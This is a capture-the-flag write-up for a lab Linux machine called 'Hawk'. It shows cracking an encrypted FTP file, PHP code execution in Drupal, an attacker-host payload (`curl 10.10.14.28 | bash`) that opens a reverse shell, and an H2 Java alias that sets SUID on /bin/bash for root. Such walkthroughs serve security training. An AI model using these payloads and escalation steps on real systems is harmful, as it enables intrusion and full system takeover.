# Hawk

**Difficulty:** Medium | **OS:** Linux | **IP:** `10.129.95.193`

## Summary
**Hawk** is a medium-difficulty Linux machine that highlights risks associated with exposed encrypted files on FTP protected by weak passphrases, unsafe PHP evaluation in CMS content, credential reuse across services, and Java alias/command execution in H2 databases running with elevated privileges. Initial access is achieved by retrieving `.drupal.txt.enc` from FTP, cracking its OpenSSL encryption passphrase (`friends`) to recover credentials (`PencilKeyboardScanner123`) and user `daniel`, authenticating to Drupal, enabling a PHP filter module to execute PHP code in content, and triggering a reverse shell. Lateral movement to `daniel` and privilege escalation to `root` are completed by forwarding port `8082` via SSH to access the H2 console and defining a Java alias (`SHELLEXEC`) inside H2 (running as `root`) to set the SUID bit on `/bin/bash`.

## Reconnaissance

### Port Scanning (Nmap)
We begin by enumerating active TCP ports and identifying running services:

- **21**: FTP (vsftpd 3.0.3)
- **22**: SSH (OpenSSH 7.6p1 Ubuntu 4)
- **80**: HTTP (Apache httpd 2.4.29 (Drupal))
- **5435**: TCP (tcpwrapped)
- **8082**: HTTP (H2 database HTTP console)
- **9092**: XmlIpcRegSvc (Service on port 9092)

### FTP, Encryption & Web Enumeration
1) Browsing port `80` shows a Drupal application with a login portal.
2) Inspecting the FTP service uncovers `.drupal.txt.enc`, which contains Base64-encoded data. Decoding Base64 reveals an OpenSSL salted encrypted file:

```
cat .drupal.txt.enc | tr -d '\n' | base64 -d > drupal.enc
file drupal.enc
```

3) Brute-forcing the OpenSSL passphrase against `rockyou.txt` identifies `friends`:

```
python openssl-bruteforce/brute.py /usr/share/wordlists/rockyou.txt openssl-bruteforce/ciphers.txt drupal.enc
```

4) Decrypting `drupal.enc` with `friends` discloses `PencilKeyboardScanner123` and references user `daniel`, allowing administrative login to the Drupal portal.

## Exploitation (Initial Access)

### Drupal PHP Filter Remote Code Execution
With administrative access in Drupal and the PHP Filter capability enabled, content fields can evaluate embedded PHP code instead of treating it purely as static text.

- **Vulnerability Mechanism:** Allowing raw PHP execution inside content nodes causes Apache (`www-data`) to interpret and run arbitrary system commands when the page is rendered.
- **Execution:**
  1) Host a reverse shell script on an attacker-controlled web server and start a listener (`nc -nlvp 443`).
  2) Insert a PHP payload into a content item with PHP filtering enabled:

```
<?php system("curl 10.10.14.28 | bash"); ?>
```

  3) Requesting the page executes the payload and establishes a reverse shell session, allowing retrieval of `user.txt`.

## Lateral Movement (daniel) & Privilege Escalation (root)

### SSH Access & Local Port Forwarding
1) Searching `/var/www/html` for configuration passwords uncovers `drupal4hawk`. Testing this password for SSH authentication as `daniel` succeeds.
2) Local host enumeration (`ps -faux`) shows an H2 database process running as `root`:

```
/usr/bin/java -jar /opt/h2/bin/h2-1.4.196.jar
```

3) Forwarding port `8082` over SSH exposes the H2 web console locally:

```
ssh daniel@10.129.95.193 -L 8082:127.0.0.1:8082
```

### H2 Database Java Alias Execution to Root
1) Connecting to the H2 console at `http://localhost:8082` allows running SQL statements under the H2 engine's `root` execution context.
2) Registering a Java `ALIAS` (`SHELLEXEC`) invokes `Runtime.getRuntime().exec(...)` to execute system commands as `root`:

```
CREATE ALIAS SHELLEXEC AS $$ String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new java.util.Scanner(Runtime.getRuntime().exec(cmd).getInputStream()).useDelimiter("\\A"); return s.hasNext() ? s.next() : "";  }$$;
CALL SHELLEXEC('chmod 4755 /bin/bash')
```

3) Running `bash -p` on the target invokes `/bin/bash` with preserved elevated privileges, granting `root` access to read `root.txt`.
